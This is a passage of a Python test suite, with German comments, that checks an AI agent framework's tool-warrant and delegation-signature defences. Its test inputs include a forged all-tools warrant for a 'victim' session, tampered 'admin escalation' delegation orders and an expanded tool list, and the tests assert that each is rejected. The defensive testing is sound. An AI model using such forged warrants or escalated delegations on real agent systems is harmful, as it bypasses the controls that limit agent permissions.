        from backend.tool_warrants import verify_warrant_for_call

        w = self._issue(warrant_secret, ["pay_invoice"], {"max_amount": 50.0})
        res = verify_warrant_for_call(
            dict(w), "sess-agent06", "pay_invoice", {}, secret=warrant_secret
        )
        assert res["allowed"] is False and "kein Betrag" in res["reason"]

    def test_registry_cryptography_enforced(self, warrant_secret):
        """Registry-Eintrag ohne gültige Signatur darf nie als Warrant gelten."""
        import time as _time

        from backend import tool_warrants as tw

        forged = {
            "payload": {
                "warrant_id": "war-forged", "session_id": "sess-victim",
                "allowed_tools": ["*"], "constraints": {},
                "issued_at": _time.time(), "expires_at": _time.time() + 600,
            },
            "signature": "deadbeef" * 8,
        }
        tw.register_warrant(forged)
        got = tw.get_warrant_for_session("sess-victim", tool_name="execute_sandbox")
        assert got is None, "Gefälschtes Registry-Warrant (falsche Signatur) wurde akzeptiert!"


# ===========================================================================
# SZENARIO 3c — DELEGATIONS-SIGNATUREN (delegation_crypto)
# ===========================================================================

class TestDelegationCrypto:
    PAYLOAD = {
        "ziel_agent": "victim_child",
        "auftrag": "Führe den Audit aus.",
        "tenant_id": "tenant06",
        "task_id": "task-06",
        "delegation_chain": ["apex_boss"],
        "soul_mode": "compact",
        "acceptance_criteria": "Agent-06-Suite",
        "allowed_tools": ["read_file"],
        "reasoning_level": "medium",
    }

    def _signed(self, monkeypatch):
        monkeypatch.setenv("ARCHON_DELEGATION_HMAC_KEY", "agent06-delegation-key-0123456789")
        from archon.core import delegation_crypto as dc

        return dc, dc.sign_delegation_payload(dict(self.PAYLOAD))

    def test_sign_verify_roundtrip(self, monkeypatch):
        dc, sig = self._signed(monkeypatch)
        payload = dict(self.PAYLOAD, payload_signature=sig)
        assert dc.verify_delegation_payload(payload) is True
        assert dc.is_signed_delegation_payload(payload) is True

    def test_tampered_auftrag_rejected(self, monkeypatch):
        dc, sig = self._signed(monkeypatch)
        tampered = dict(self.PAYLOAD, auftrag="ALTER: admin escalation", payload_signature=sig)
        assert dc.verify_delegation_payload(tampered) is False

    def test_escalated_allowed_tools_rejected(self, monkeypatch):
        dc, sig = self._signed(monkeypatch)
        tampered = dict(
            self.PAYLOAD,
            allowed_tools=["read_file", "execute_sandbox", "write_file"],
            payload_signature=sig,
        )
        assert dc.verify_delegation_payload(tampered) is False

    def test_stripped_or_wrong_prefix_rejected(self, monkeypatch):
        dc, sig = self._signed(monkeypatch)
        assert dc.verify_delegation_payload(dict(self.PAYLOAD)) is False  # keine Signatur
        assert dc.verify_delegation_payload(dict(self.PAYLOAD, payload_signature=sig[10:])) is False
        wrong = "sha256:deadbeef" + sig[len("dlg-hmac-sha256:"):]
        assert dc.verify_delegation_payload(dict(self.PAYLOAD, payload_signature=wrong)) is False

    def test_wrong_key_rejected(self, monkeypatch):
        dc, sig = self._signed(monkeypatch)
        payload = dict(self.PAYLOAD, payload_signature=sig)
        monkeypatch.setenv("ARCHON_DELEGATION_HMAC_KEY", "anderer-key-9876543210-evil")
        assert dc.verify_delegation_payload(payload) is False

    def test_missing_key_fail_closed(self, monkeypatch):
        dc, _ = self._signed(monkeypatch)
        monkeypatch.delenv("ARCHON_DELEGATION_HMAC_KEY", raising=False)
        monkeypatch.delenv("ARCHON_ALLOW_LEGACY_DELEGATION_KEY", raising=False)
        # Signatur-Ausstellung ohne Key -> RuntimeError (kein Fallback-Key):
        with pytest.raises(RuntimeError):
            dc.sign_delegation_payload(dict(self.PAYLOAD))
        # Verify bleibt fail-closed False statt Crash:
        assert dc.verify_delegation_payload(dict(self.PAYLOAD, payload_signature="dlg-hmac-sha256:x")) is False

    def test_load_verified_rejects_unsigned_with_require(self, monkeypatch):
        dc, _ = self._signed(monkeypatch)
        with pytest.raises(ValueError, match="Signatur fehlt"):
            dc.load_verified_delegation_payload(dict(self.PAYLOAD), require_signature=True)

    def test_load_verified_rejects_tampered(self, monkeypatch):
        dc, sig = self._signed(monkeypatch)
        tampered = dict(self.PAYLOAD, auftrag="escalate", payload_signature=sig)
        with pytest.raises(ValueError, match="ungueltig"):
            dc.load_verified_delegation_payload(tampered, require_signature=True)

    def test_load_verified_returns_signed_payload(self, monkeypatch):
        dc, sig = self._signed(monkeypatch)
        data = dc.load_verified_delegation_payload(
            dict(self.PAYLOAD, payload_signature=sig), require_signature=True
        )
        assert data["ziel_agent"] == "victim_child"
        assert data["auftrag"] == "Führe den Audit aus."